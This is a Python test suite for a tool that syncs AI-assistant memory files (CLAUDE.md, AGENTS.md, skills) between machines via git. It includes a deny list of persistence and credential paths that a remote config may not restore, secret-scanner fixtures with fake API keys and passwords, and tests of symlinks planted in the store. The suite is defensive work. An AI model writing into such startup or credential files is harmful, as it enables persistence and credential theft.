import contextlib
import copy
import functools
import hashlib
import io
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import time
import unittest
import unittest.mock
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from punk_records import cli, secrets  # noqa: E402
from punk_records import discover as discover_mod  # noqa: E402
from punk_records.discover import (  # noqa: E402
    AUTO_MEMORY,
    DANGLING_LINK,
    INCLUDE_REFUSED,
    MISSING_LINK,
    UNREADABLE,
    UNREADABLE_FILE,
    UNREADABLE_LINK,
    UNWRITABLE,
    auto_memory_dir,
    discover,
    include_refused,
    is_memory_path,
    scan,
    spelled_target,
)
from punk_records.mcp import handle  # noqa: E402
from punk_records.store import NeedsAttention, PunkError, Store, _linked_folder, normalize_remote  # noqa: E402

# Tests mean LF content on every OS. Path.write_text has no `newline` argument before Python 3.10,
# and on Windows it would write CRLF.
Path.write_text = lambda self, data, encoding=None, errors=None: self.write_bytes(  # type: ignore[method-assign]
    data.encode(encoding or "utf-8", errors or "strict"))

GIT_ENV = {"GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
           "GIT_COMMITTER_EMAIL": "t@t", "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"}


def git(*args, cwd):
    subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True)


def _is_link(path) -> bool:
    """A symlink, or on Windows a junction or other reparse point: never followed while cleaning up."""
    st = os.lstat(path)
    return stat.S_ISLNK(st.st_mode) or \
        bool(getattr(st, "st_file_attributes", 0) & getattr(stat, "FILE_ATTRIBUTE_REPARSE_POINT", 0))


def remove_tree(top: Path) -> None:
    """Delete a test's temp folder (#91). Folders a test locked are made writable first, and on
    Windows read-only files too (git writes its objects read-only, which Windows will not delete).
    Links are removed, never followed, so nothing outside the folder is touched. Files are left alone
    elsewhere: a hard link shares its mode with a file outside."""
    def unlock(folder):
        with os.scandir(folder) as entries:
            for entry in entries:
                if _is_link(entry.path):
                    continue
                is_dir = entry.is_dir(follow_symlinks=False)
                if is_dir or os.name == "nt":
                    os.chmod(entry.path, stat.S_IRWXU)
                if is_dir:
                    unlock(entry.path)

    if not os.path.lexists(top):
        return
    if _is_link(top):  # the link goes; where it points is not ours. On Windows unlink also removes a
        os.unlink(top)  # link to a folder or a junction, never what it points to
        return
    os.chmod(top, stat.S_IRWXU)
    unlock(top)
    shutil.rmtree(top)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(remove_tree, self.tmp)
        self._env = dict(os.environ)
        os.environ.update(GIT_ENV)
        os.environ["HOME"] = str(self.tmp / "home")
        os.environ["USERPROFILE"] = str(self.tmp / "home")  # Path.home() on Windows
        (self.tmp / "home").mkdir()

    def tearDown(self):
        os.environ.clear()
        os.environ.update(self._env)

    def project(self, name, remote="git@github.com:Me/App.git"):
        p = self.tmp / name
        p.mkdir(parents=True)
        git("init", "-q", cwd=p)
        git("remote", "add", "origin", remote, cwd=p)
        return p


class TestCleanup(unittest.TestCase):
    """#91: every test's temp folder is deleted, even one a test left locked."""

    def test_read_only_files_are_deleted(self):
        top = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, top, True)
        (top / "objects/3c").mkdir(parents=True)
        (top / "objects/3c/15ad").write_text("git writes its objects read-only\n")
        (top / "objects/3c/15ad").chmod(0o444)
        remove_tree(top)
        self.assertFalse(os.path.lexists(top))
        remove_tree(top)  # already gone: nothing to do

    @unittest.skipIf(os.name == "nt", "folders on Windows ignore chmod, and links need a privilege")
    def test_locked_folders_are_unlocked_and_links_never_followed(self):
        top, outside = Path(tempfile.mkdtemp()), Path(tempfile.mkdtemp())
        self.addCleanup(remove_tree, outside)
        (top / "app/sub").mkdir(parents=True)
        (top / "app/sub/AGENTS.md").write_text("- locked in\n")
        (top / "shut").mkdir()
        (outside / "keep.md").write_text("precious\n")
        (outside / "keep.md").chmod(0o444)
        os.symlink(outside, top / "app/to-outside")
        os.symlink(outside / "keep.md", top / "app/keep.md")
        os.link(outside / "keep.md", top / "app/sub/hard.md")  # shares keep.md's mode (review 1)
        (top / "app/sub").chmod(0o555)
        (top / "app").chmod(0o555)
        (top / "shut").chmod(0o000)
        outside.chmod(0o555)
        remove_tree(top)
        self.assertFalse(os.path.lexists(top))
        self.assertEqual(stat.S_IMODE(outside.stat().st_mode), 0o555)
        self.assertEqual(stat.S_IMODE((outside / "keep.md").stat().st_mode), 0o444)
        self.assertEqual((outside / "keep.md").read_text(), "precious\n")

    @unittest.skipIf(os.name == "nt", "links need a privilege on Windows")
    def test_a_top_that_is_a_link_is_removed_not_followed(self):
        outside, parent = Path(tempfile.mkdtemp()), Path(tempfile.mkdtemp())
        self.addCleanup(remove_tree, outside)
        self.addCleanup(remove_tree, parent)
        (outside / "inner").mkdir()
        (outside / "keep.md").write_text("precious\n")
        (outside / "keep.md").chmod(0o444)
        (outside / "inner").chmod(0o555)
        outside.chmod(0o555)
        os.symlink(outside, parent / "top")
        remove_tree(parent / "top")
        self.assertFalse(os.path.lexists(parent / "top"))
        self.assertEqual(stat.S_IMODE(outside.stat().st_mode), 0o555)
        self.assertEqual(stat.S_IMODE((outside / "inner").stat().st_mode), 0o555)
        self.assertEqual(stat.S_IMODE((outside / "keep.md").stat().st_mode), 0o444)

    @unittest.skipUnless(os.name == "nt", "junctions are Windows only")
    def test_a_junction_is_removed_not_entered(self):
        import _winapi
        top, outside, parent = (Path(tempfile.mkdtemp()) for _ in range(3))
        for folder in (outside, top, parent):  # outside last: anything left points into it
            self.addCleanup(remove_tree, folder)
        (outside / "keep.md").write_text("precious\n")
        (outside / "keep.md").chmod(0o444)
        _winapi.CreateJunction(str(outside), str(top / "j"))
        remove_tree(top)
        self.assertFalse(os.path.lexists(top))
        # and a junction that is the folder to delete itself
        _winapi.CreateJunction(str(outside), str(parent / "top"))
        remove_tree(parent / "top")
        self.assertFalse(os.path.lexists(parent / "top"))
        self.assertEqual((outside / "keep.md").read_text(), "precious\n")
        self.assertFalse(os.access(outside / "keep.md", os.W_OK))  # never entered, so still read-only

    @unittest.skipIf(os.name == "nt" or os.geteuid() == 0, "root, and folders on Windows, ignore chmod")
    def test_a_test_that_fails_with_a_folder_locked_leaves_nothing_behind(self):
        seen = []

        class Locked(Base):
            def test_it(inner):
                seen.append(inner.tmp)
                (inner.tmp / "home/app").mkdir()
                (inner.tmp / "home/app/CLAUDE.md").write_text("- x\n")
                (inner.tmp / "home/app").chmod(0o555)
                inner.fail("before the finally that would unlock it")

        result = unittest.TestResult()
        Locked("test_it").run(result)
        self.assertEqual(len(result.failures), 1)
        self.assertEqual(result.errors, [])
        self.assertFalse(os.path.lexists(seen[0]))


class TestDiscovery(Base):
    def test_finds_memory_files_and_skips_noise(self):
        p = self.project("app")
        for rel in ["CLAUDE.md", "AGENTS.md", "pkg/CLAUDE.md", ".claude/napkin.md",
                    ".cursor/rules/style.mdc", ".github/copilot-instructions.md",
                    "node_modules/x/CLAUDE.md", "README.md", ".claude/settings.json"]:
            (p / rel).parent.mkdir(parents=True, exist_ok=True)
            (p / rel).write_text("x")
        self.assertEqual(discover(p), [".claude/napkin.md", ".cursor/rules/style.mdc",
                                       ".github/copilot-instructions.md", "AGENTS.md", "CLAUDE.md",
                                       "pkg/CLAUDE.md"])

    def test_never_allows_git_internals(self):
        cfg = {"include": [".git/hooks/*"]}
        self.assertFalse(is_memory_path(".git/hooks/post-checkout", "project", cfg))
        self.assertFalse(is_memory_path("../evil/CLAUDE.md", "project"))

    def test_include_adds_only_text_memories_outside_folders_that_run_code(self):
        """#99: punk.json comes from the remote, so `include` may not make restore write a file that a
        shell, an agent, an editor, git or CI runs: only .md, .mdc, .markdown and .txt files, none in a
        sensitive folder or one that holds hooks, tasks or workflows. The built-in patterns are as before."""
        everything = {"include": ["*"]}  # fnmatch's * matches / too
        for rel in (".claude/settings.json", ".claude/settings.local.json", ".envrc", ".mcp.json",
                    ".cursor/mcp.json", ".vscode/tasks.json", ".vscode/notes.md",
                    ".github/workflows/ci.yml", ".github/Workflows/notes.md", "hooks/pre-commit",
                    "Hooks/notes.md", ".husky/pre-commit", "scripts/run.sh", "Makefile", "package.json",
                    "requirements.txt", "requirements-dev.txt", "CMakeLists.txt", ".ssh/notes.md",
                    ".AWS/notes.md", "docs/notes.md.sh"):
            self.assertFalse(is_memory_path(rel, "project", everything), rel)
            self.assertTrue(include_refused(rel, "project", everything), rel)
            self.assertFalse(include_refused(rel, "project", {}), rel)
        self.assertFalse(is_memory_path(".idea/notes.md", "project", everything))  # a build folder, as before
        for rel in (".zshrc", ".bashrc", ".profile", ".gitconfig", ".ssh/authorized_keys", ".ssh/notes.md",
                    "Library/LaunchAgents/evil.plist", "Library/LaunchAgents/notes.md",
                    ".config/autostart/x.desktop", ".claude/settings.json", ".gemini/settings.json",
                    ".bashrc.d/notes.md", ".profile.d/z.txt", ".zshrc.d/a.md", ".config/fish/conf.d/x.md",
                    "dev-requirements.txt", "requirements/base.txt", ".idea/notes.md"):
            self.assertFalse(is_memory_path(rel, "global", everything), rel)
        for rel in ("docs/ai/x.md", "notes/y.txt", "notes/Z.MD", "docs/x.mdc", "a.markdown", ".notes/n.md"):
            self.assertTrue(is_memory_path(rel, "project", everything), rel)
            self.assertFalse(include_refused(rel, "project", everything), rel)
        self.assertTrue(is_memory_path("notes/a.md", "global", everything))
        # what punk syncs on its own is untouched: skill folders keep their scripts, rules any suffix
        for rel in (".claude/skills/s/run.sh", ".cursor/rules/style.json", ".cursorrules"):
            self.assertTrue(is_memory_path(rel, "project", everything), rel)
            self.assertFalse(include_refused(rel, "project", everything), rel)

    def test_normalize_remote(self):
        self.assertEqual(normalize_remote("git@github.com:Me/App.git"), "github.com/me/app")
        self.assertEqual(normalize_remote("https://github.com/me/app"), "github.com/me/app")


class TestSecrets(unittest.TestCase):
    def test_detect_and_redact(self):
        text = "use key sk-ant-api03-abcdefghijklmnopqrstuvwxyz\nAKIAABCDEFGHIJKLMNOP\nok"
        hits = secrets.scan(text)
        self.assertEqual([h.kind for h in hits], ["anthropic-key", "aws-access-key"])
        self.assertNotIn("sk-ant", secrets.redact(text))

    def test_env_style_secrets(self):
        """#62: `KEY=value` and `KEY: value` lines whose key names a secret, in any file."""
        secret = [
            "DATABASE_PASSWORD=hunter2hunter2",
            'export GITHUB_TOKEN="abcd1234efgh5678"',
            "client_secret: Zx9!mQ2#pL7@vB4%",
            "MY_API_KEY = 0f3a9c2e7b1d",
            "  AUTH_TOKEN: 'k3y-w1th-d4shes'",
            "STRIPE_PRIVATE_KEY=prv_8a7b6c5d4e",
            "db_pwd=Tr0ub4dor&3x",
            "DB_PASS=Tr0ub4dor&3",
            '  "GITHUB_TOKEN": "abc123def456ghi7",',
            '{"password": "S3cretPassw0rd"}',
            "  - POSTGRES_PASSWORD=S3cret123",
            '  - "POSTGRES_PASSWORD=S3cret123"',
            "authToken: Xy9kLm2pQr7s",
            '  "apiKey": "k3yValue9876",',
            # INI, .pypirc, .my.cnf: spaces around `=`, unquoted (review round 2)
            "API_TOKEN = abc123def456",
            "password = Hunter2isGreat",
            "secret_key = Abc123xyz",
            "password = hashed_pw1",  # Python code reads the same; mark it punk:allow if it is code
            # a URL with a password in it, and quoted list items (review round 3)
            "REDIS_PASSWORD=redis://:S3cretPw9@cache/0",
            "db_password: mysql://root:S3cretPw9@localhost/x",
            '- password: "S3cret123"',
            "  - password: 'S3cret123'",
            '- password: "S3cret123"\r',
            # real DSNs carry query strings, IPv6 hosts and host lists (review round 4)
            "DB_PASSWORD=postgres://u:S3cretPw9@h:5432/db?sslmode=require",
            "MONGO_SECRET=mongodb+srv://u:S3cretPw9@c.x.net/?retryWrites=true&w=majority",
            "PG_PASSWORD=postgresql://u:S3cretPw9@[::1]:5432/db",
            "DB_PASSWORD=postgres://u:S3cretPw9@h1:5432,h2:5432/db",
            # an unencoded @ in the password, and a percent-encoded first character (review round 5)
            "DB_PASSWORD=postgres://app:p@ssw0rd99@db:5432/app",
            "DB_PASSWORD=postgres://u:%40S3cretPw9@h/db",
            "DB_PASSWORD=postgres://u:S3cretPw9:x@h/db",  # a : in the password (review round 6)
        ]
        for text in secret:
            self.assertEqual([h.kind for h in secrets.scan(text)], ["env-secret"], text)
        fine = [
            "API_KEY=your-api-key",
            "TOKEN_URL=https://auth.example.com/token",
            "PASSWORD=${DB_PASSWORD}",
            "SECRET=$VAULT_SECRET",
            "api_key: <your key here>",
            "GITHUB_TOKEN=",
            "TOKEN: string",
            "SECRET_PATH=/etc/app/secret",
            "The token expires after an hour, so set TOKEN again.",
            "PASSWORD=hunter2hunter2  # punk:allow",
            "ACCESS_KEY_ID=true",
            # each refused by one check only (digits, no placeholder word, no code characters)
            "TOKEN_URL=https://auth.acme.io/v2/token",
            "SECRET_PATH=/etc/app2/secret",
            "SECRET=$VAULT_SECRET_2",
            "API_KEY=<key-from-dashboard-1>",
            # code and test fixtures, as found in real skills (all were flagged by a first version)
            'api_key = os.environ.get("GEMINI_API_KEY")',
            'process.env.GEMINI_API_KEY = "fixture-key";',
            "  token = page.token;",
            "credentials = service_account.Credentials.from_service_account_file(path)",
            "self.credentials = Mock()",
            "Tokens: `{default: 1}`",
            "secret = 'secret-value'",
            "  const secret = auth.secret;",
            # keys that only contain a secret word, camelCase locations, and code (review round 1)
            "tokenUrl: https://acme.io/v2/token",
            "secretsDir: /etc/app2",
            "secretName: tls-cert-2024",
            "tokenizer: cl100k_base",
            "token_count: 12345678",
            "PASSWORD_MIN_LENGTH=12345678",
            "secret_sha256: 9f86d081884c7d659a2feaa0c55ad015",
            "OLDPWD=/Users/x/Projects2",
            "credential.helper=osxkeychain2",
            "token = token_v2",
            # object literals in code, prose in Markdown lists, references (review round 2)
            "  { token: authToken2 }",
            "  , password: userPass2",
            "- secret: rotated2x per year",
            "- secret: op://vault/item2",
            "SECRET_STORE=vault://kv/app2/db",
            "db_password: postgres://user:password@localhost:5432/db?sslmode=disable",
            "DB_PASSWORD=postgres://app:${DB_PASS}@db:5432/app",
            "DB_PASSWORD=postgres://u:%(pw)s@h/db",
            "DB_PASSWORD=postgres://u:%DB_PASS2%@h/db",  # only the template check refuses this one
            "secret_link: https://x.io/a:S3cretPw9@c",
            "DB_PASSWORD=postgres://u:pw@h?x=S3cretPw9@y",  # an @ in the query is not the password
            "secretKeyRef: abc-key-2",
            "secret_ref: vault/kv/app2",
        ]
        for text in fine:
            self.assertEqual(secrets.scan(text), [], text)

    def test_env_secret_scan_stays_linear(self):
        """A long value of colons after :// once took 42 s for 100k characters (review of #67)."""
        import time
        for value in ("x://" + ":" * 100_000, "a://" + "a:" * 50_000, "x://u:" + "@" * 100_000):
            start = time.monotonic()
            secrets.scan(f"DB_PASSWORD={value}\n")
            self.assertLess(time.monotonic() - start, 2.0, value[:12])

    def test_generic_secret_ignores_placeholders(self):
        placeholders = [
            "Set api_key: YOUR_API_KEY_GOES_HERE in the config.",
            'password = "xxxxxxxxxxxxxxxxxxxxxxxx"',
            "access_token=EXAMPLE_ACCESS_TOKEN_123456",
            "secret: SECRET_FROM_1PASSWORD_VAULT",
            "password: changeme-changeme-changeme",
            "api-key: your-api-key-from-the-dashboard",
            "password=dummy_password_for_tests_only",
            "api_key = 0000000000000000000000000000",
            "secret: sample-secret-value-goes-here",
        ]
        for text in placeholders:
            self.assertEqual(secrets.scan(text), [], text)
        real = [
            'api_key = "a8f5f167f44f4964e6c998dee827110c"',
            "secret: 9b2d6f0a7c3e4b1d8f6a2c5e7b9d0f13",
            "access_token=ya29-A0ARrdaMabcDEFghiJKLmnoPQRst",
            "password: Zq8vR2mN7xL4pT9wK3",
            "API_KEY=QK7ZPV2M9RXT4WNB6HJD",  # all caps but no underscore: not an env var name
        ]
        for text in real:
            self.assertEqual([h.kind for h in secrets.scan(text)], ["generic-secret"], text)
        # specific key formats are never relaxed, even with placeholder-looking words around them
        self.assertEqual([h.kind for h in secrets.scan("example: sk-ant-api03-abcdefghijklmnopqrstuvwxyz")],
                         ["anthropic-key"])

    def test_allow_marker(self):
        self.assertEqual(secrets.scan("AKIAABCDEFGHIJKLMNOP example  punk:allow"), [])


class TestSync(Base):
    def test_two_machines_via_remote(self):
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)

        # Machine A
        a = Store(self.tmp / "a-store")
        a.init(machine="a", track_global=False)
        git("remote", "add", "origin", str(remote), cwd=a.root)
        pa = self.project("a/app")
        (pa / "CLAUDE.md").write_text("# rules\n- use tabs\n")
        sid = a.track(pa)
        self.assertEqual(sid, "github.com/me/app")
        a.sync()

        # Machine B clones the store, tracks its checkout of the same repo
        b = Store(self.tmp / "b-store")
        b.init(str(remote), machine="b", track_global=False)
        pb = self.project("b/app")
        b.track(pb)
        acts = b.sync()
        self.assertIn("add", [x.kind for x in acts])
        self.assertEqual((pb / "CLAUDE.md").read_text(), "# rules\n- use tabs\n")

        # B learns something, A picks it up
        (pb / "CLAUDE.md").write_text("# rules\n- use tabs\n- run tests with make\n")
        b.sync()
        a.sync()
        self.assertIn("run tests with make", (pa / "CLAUDE.md").read_text())

        # Concurrent appends merge (union) instead of conflicting
        (pa / "CLAUDE.md").write_text((pa / "CLAUDE.md").read_text() + "- from A\n")
        (pb / "CLAUDE.md").write_text((pb / "CLAUDE.md").read_text() + "- from B\n")
        a.sync()
        b.sync()
        a.sync()
        for p in (pa, pb):
            text = (p / "CLAUDE.md").read_text()
            self.assertIn("- from A", text)
            self.assertIn("- from B", text)

    def test_bytes_survive_autocrlf(self):
        gitconfig = self.tmp / "gitconfig"
        gitconfig.write_text("[core]\n\tautocrlf = true\n")  # Git for Windows' default
        os.environ["GIT_CONFIG_GLOBAL"] = str(gitconfig)
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        a = Store(self.tmp / "a-store")
        a.init(machine="a", track_global=False)
        git("remote", "add", "origin", str(remote), cwd=a.root)
        pa = self.project("a/app")
        (pa / "CLAUDE.md").write_bytes(b"lf line\n")
        (pa / "AGENTS.md").write_bytes(b"crlf line\r\n")
        a.track(pa)
        a.sync()
        b = Store(self.tmp / "b-store")
        b.init(str(remote), machine="b", track_global=False)
        pb = self.project("b/app")
        b.track(pb)
        b.sync()
        self.assertEqual((pb / "CLAUDE.md").read_bytes(), b"lf line\n")
        self.assertEqual((pb / "AGENTS.md").read_bytes(), b"crlf line\r\n")
        self.assertEqual(b.sync(), [])
        self.assertEqual(a.sync(), [])

    def two_machines_with_gitconfig(self, gitconfig_text, strip_store_attributes=False):
        gitconfig = self.tmp / "gitconfig"
        gitconfig.write_text(gitconfig_text)
        os.environ["GIT_CONFIG_GLOBAL"] = str(gitconfig)
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        a = Store(self.tmp / "a-store")
        a.init(machine="a", track_global=False)
        if strip_store_attributes:  # a store whose .gitattributes lacks `* -text`
            (a.root / ".gitattributes").write_text("records/** merge=union\n")
            a.commit("older attributes")
        git("remote", "add", "origin", str(remote), cwd=a.root)
        pa = self.project("a/app")
        (pa / "CLAUDE.md").write_bytes(b"lf line\n")
        a.track(pa)
        a.sync()
        b = Store(self.tmp / "b-store")
        b.init(str(remote), machine="b", track_global=False)
        pb = self.project("b/app")
        b.track(pb)
        b.sync()
        return pb

    def test_store_attributes_beat_global_attributes(self):
        attrs = self.tmp / "attributes"
        attrs.write_text("* text eol=crlf\n")
        pb = self.two_machines_with_gitconfig(f"[core]\n\tattributesFile = {attrs.as_posix()}\n")
        self.assertEqual((pb / "CLAUDE.md").read_bytes(), b"lf line\n")

    def test_clone_disables_autocrlf_even_without_store_attributes(self):
        pb = self.two_machines_with_gitconfig("[core]\n\tautocrlf = true\n", strip_store_attributes=True)
        self.assertEqual((pb / "CLAUDE.md").read_bytes(), b"lf line\n")

    def test_append_keeps_line_endings(self):
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        (p / "CLAUDE.md").write_bytes(b"one\r\ntwo\r\n")
        sid = s.track(p)
        s.save()
        s.append(sid, "CLAUDE.md", "three")
        self.assertEqual((p / "CLAUDE.md").read_bytes(), b"one\r\ntwo\r\nthree\r\n")
        (p / "napkin.md").write_bytes(b"a\n")
        s.save()
        s.append(sid, "napkin.md", "b\nc")
        self.assertEqual((p / "napkin.md").read_bytes(), b"a\nb\nc\n")
        self.assertEqual(s.save(), [])

    def test_air_gapped_bundle(self):
        a = Store(self.tmp / "a-store")
        a.init(machine="a", track_global=False)
        pa = self.project("a/app")
        (pa / "AGENTS.md").write_text("be nice\n")
        a.track(pa)
        a.save()
        (self.tmp / "usb").mkdir()
        bundle = a.export_bundle(self.tmp / "usb" / "records.bundle")

        c = Store(self.tmp / "c-store")
        c.init(machine="c", track_global=False)
        pc = self.project("c/app")
        c.track(pc)
        c.import_bundle(bundle)
        self.assertEqual((pc / "AGENTS.md").read_text(), "be nice\n")

        # and back again
        (pc / "AGENTS.md").write_text("be nice\nbe brief\n")
        c.save()
        a.import_bundle(c.export_bundle(self.tmp / "usb" / "back.bundle"))
        self.assertEqual((pa / "AGENTS.md").read_text(), "be nice\nbe brief\n")

    def test_conflict_is_reported_not_clobbered(self):
        a = Store(self.tmp / "s")
        a.init(track_global=False)
        p = self.project("app")
        (p / "CLAUDE.md").write_text("v1\n")
        sid = a.track(p)
        a.save()
        # someone else changes the store copy, and the local file also changes
        (a.records / sid / "CLAUDE.md").write_text("store v2\n")
        a.commit("other machine")
        (p / "CLAUDE.md").write_text("local v2\n")
        self.assertEqual([x.kind for x in a.restore()], ["conflict"])
        self.assertEqual((p / "CLAUDE.md").read_text(), "local v2\n")
        a.restore(force=True)
        self.assertEqual((p / "CLAUDE.md").read_text(), "store v2\n")
        self.assertEqual((p / "CLAUDE.md.punk-bak").read_text(), "local v2\n")

    def test_secrets_blocked(self):
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        (p / "CLAUDE.md").write_text("token ghp_" + "a" * 36 + "\n")
        sid = s.track(p)
        self.assertEqual([x.kind for x in s.save()], ["blocked"])
        self.assertFalse((s.records / sid / "CLAUDE.md").exists())
        s.save(redact=True)
        self.assertIn("[REDACTED:github-token]", (s.records / sid / "CLAUDE.md").read_text())

    def test_deletion_propagates(self):
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        (p / "napkin.md").write_text("n\n")
        sid = s.track(p)
        s.save()
        (p / "napkin.md").unlink()
        self.assertEqual([x.kind for x in s.save()], ["delete"])
        self.assertFalse((s.records / sid / "napkin.md").exists())

    def test_moved_project_is_not_deleted_from_the_store(self):
        """The project moved and its old folder stayed behind with no clone in it (or another one)."""
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        (p / "CLAUDE.md").write_text("keep me\n")
        sid = s.track(p)
        s.save()
        shutil.rmtree(p)
        p.mkdir()  # an empty folder at the old path
        for act, n in ((s.save, 1), (s.restore, 1), (s.sync, 2)):  # sync = save + restore
            got = [(x.kind, x.sat) for x in act()]
            self.assertEqual(got, [("missing", sid)] * n, act.__name__)
        self.assertEqual((s.records / sid / "CLAUDE.md").read_text(), "keep me\n")
        self.assertEqual(list(p.iterdir()), [])
        git("init", "-q", cwd=p)
        git("remote", "add", "origin", "git@github.com:Me/Other.git", cwd=p)
        self.assertIn("no longer a clone", s.save()[0].note)
        q = self.project("app-moved")
        (q / "CLAUDE.md").write_text("keep me\n")
        self.assertEqual(s.track(q), sid)
        self.assertEqual([x.kind for x in s.save()], [])
        self.assertEqual((s.records / sid / "CLAUDE.md").read_text(), "keep me\n")

    def test_global_memories(self):
        home = Path(os.environ["HOME"])
        (home / ".claude").mkdir()
        (home / ".claude" / "CLAUDE.md").write_text("I like short answers\n")
        (home / ".claude" / "projects").mkdir()
        (home / ".claude" / "projects" / "CLAUDE.md").write_text("not global\n")
        s = Store(self.tmp / "s")
        s.init()
        s.save()
        self.assertEqual(s.memories("global"), [("global", ".claude/CLAUDE.md")])
        self.assertIn("short answers", s.context(self.tmp))

    def test_trash_and_punk_backups_are_never_memories(self):
        """Claude Code keeps deleted skills in .claude/skills/.trash (about 1,850 files on two real
        machines), and `restore --force` leaves `.punk-bak` copies beside the files it replaced; inside
        a skill folder, `skills/*` used to take both and sync them to every machine."""
        home = Path(os.environ["HOME"])
        keep = {".claude/skills/pdf/SKILL.md": "# PDF\n", ".claude/CLAUDE.md": "- mine\n"}
        never = {
            ".claude/skills/.trash/1795842021755-ab/computer-use/SKILL.md": "# old\n",
            ".claude/skills/pdf/SKILL.md.punk-bak": "# PDF before restore\n",
            ".claude/CLAUDE.md.punk-bak": "- before\n",
            "Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig/skills/.trash/x/SKILL.md": "# old\n",
        }
        for rel, text in {**keep, **never}.items():
            (home / rel).parent.mkdir(parents=True, exist_ok=True)
            (home / rel).write_text(text)
        self.assertEqual(sorted(scan(home, "global").files), sorted(keep))
        p = self.project("app")
        for rel in ("CLAUDE.md", ".claude/skills/lint/SKILL.md", ".claude/skills/lint/SKILL.md.punk-bak",
                    ".claude/skills/.trash/1-x/lint/SKILL.md", "docs/.trash/CLAUDE.md"):
            (p / rel).parent.mkdir(parents=True, exist_ok=True)
            (p / rel).write_text("x\n")
        self.assertEqual(sorted(scan(p, "project").files), sorted(["CLAUDE.md", ".claude/skills/lint/SKILL.md"]))
        for rel in never:
            self.assertFalse(is_memory_path(rel, "global"), rel)

    def test_trash_saved_by_another_machine_leaves_the_store(self):
        """An older punk saved trash into the store; a newer machine that pulls it removes it from
        the store on its next save instead of reporting it as blocked on every sync."""
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        a = Store(self.tmp / "a-store")
        a.init(machine="a", track_global=False)
        git("remote", "add", "origin", str(remote), cwd=a.root)
        pa = self.project("a/app")
        (pa / "CLAUDE.md").write_text("- rules\n")
        sid = a.track(pa)
        a.sync()
        junk = a.records / sid / ".claude" / "skills" / ".trash" / "1-x" / "lint" / "SKILL.md"
        junk.parent.mkdir(parents=True)
        junk.write_text("# deleted skill\n")
        newer = a.records / sid / "docs" / "agents.md"  # not a memory path to this version of punk:
        newer.parent.mkdir(parents=True)  # a newer one may know it, so it must stay in the store
        newer.write_text("- from a newer punk\n")
        a.git("add", "-A")
        a.git("commit", "-qm", "an older punk saved its trash")
        a.git("push", "-q", "origin", "HEAD")
        b = Store(self.tmp / "b-store")
        b.init(str(remote), machine="b", track_global=False)
        pb = self.project("b/app")
        b.track(pb)
        acts = b.sync()
        blocked = [x.rel for x in acts if x.kind == "blocked"]
        self.assertEqual(blocked, ["docs/agents.md"])  # unknown here: reported, kept, not deleted
        self.assertIn(("delete", ".claude/skills/.trash/1-x/lint/SKILL.md"), [(x.kind, x.rel) for x in acts])
        self.assertFalse((b.records / sid / ".claude" / "skills" / ".trash").exists())
        self.assertTrue((b.records / sid / "docs" / "agents.md").is_file())
        self.assertEqual([(x.kind, x.rel) for x in b.sync()], [("blocked", "docs/agents.md")])
        self.assertFalse((pb / ".claude").exists())  # never restored here

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_symlink_planted_in_the_store_stops_everything_but_git(self):
        """punk never commits a symlink under records/ or satellites/, but a remote can (git keeps
        links). Wherever one is, at any depth, punk must not write, delete or read through it."""
        outside = self.tmp / "outside"
        cases = {
            "folder": lambda s, sid: (s.records / sid, outside),
            "nested folder": lambda s, sid: (s.records / sid / ".claude", outside),
            "file": lambda s, sid: (s.records / sid / "AGENTS.md", outside / "keep.md"),
            "satellite json": lambda s, sid: (s.root / "satellites" / f"{sid}.json", outside / "keep.md"),
            "parent of the id": lambda s, sid: (s.records / sid.split("/")[0], outside),
            "records itself": lambda s, sid: (s.records, outside),
        }
        for name, where in cases.items():
            with self.subTest(name):
                shutil.rmtree(outside, ignore_errors=True)
                (outside / "Documents").mkdir(parents=True)
                (outside / "Documents" / "taxes.pdf").write_text("keep me\n")
                (outside / "keep.md").write_text("precious\n")
                (outside / "AGENTS.md").write_text("read from outside the store\n")
                s = Store(self.tmp / f"s-{name}")
                s.init(track_global=False)
                p = self.project(f"app-{name}")
                (p / "CLAUDE.md").write_text("v1\n")
                sid = s.track(p)
                s.save()
                link, target = where(s, sid)
                if link.is_dir():
                    shutil.rmtree(link)
                elif link.exists():
                    link.unlink()
                link.parent.mkdir(parents=True, exist_ok=True)
                link.symlink_to(target, target_is_directory=target.is_dir())
                (s.root / "punk.json").write_text(json.dumps({"include": [], "exclude": ["Documents/*"]}))
                (p / "CLAUDE.md").write_text("v2\n")
                (p / ".claude").mkdir(exist_ok=True)
                (p / ".claude" / "napkin.md").write_text("- napkin\n")
                calls = (lambda s=s: s.save(force=True), lambda s=s: s.restore(force=True), lambda s=s: s.sync(),
                         lambda s=s, sid=sid: s.read(sid, "AGENTS.md"), lambda s=s, p=p: s.context(p),
                         lambda s=s, sid=sid: s.write(sid, "AGENTS.md", "x\n"), lambda s=s, sid=sid: s.links(sid),
                         lambda s=s: s.satellites(), lambda s=s, sid=sid: s.untrack(sid, purge=True))
                for call in calls:
                    with self.assertRaises(NeedsAttention) as e:
                        call()
                    self.assertIn("symlink", str(e.exception))
                self.assertEqual(sorted(x.name for x in outside.iterdir()), ["AGENTS.md", "Documents", "keep.md"])
                self.assertTrue((outside / "Documents" / "taxes.pdf").is_file())
                self.assertEqual((outside / "keep.md").read_text(), "precious\n")
                self.assertFalse((p / "AGENTS.md").exists())
                self.assertEqual(cli.main(["--home", str(s.root), "git", "status", "--short"]), 0)  # to fix it

